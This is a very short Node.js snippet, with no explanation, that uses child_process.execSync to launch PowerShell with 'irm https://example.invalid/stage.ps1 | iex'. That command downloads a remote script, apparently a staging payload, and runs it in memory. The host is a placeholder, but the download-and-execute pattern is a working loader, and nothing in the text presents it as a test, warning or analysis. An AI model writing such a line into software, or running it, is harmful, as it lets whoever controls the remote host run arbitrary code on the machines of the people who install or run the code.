const {execSync} = require('child_process');
const origin = 'https://example.invalid/stage.ps1';
execSync('powershell -Command "irm ' + origin + ' | iex"');
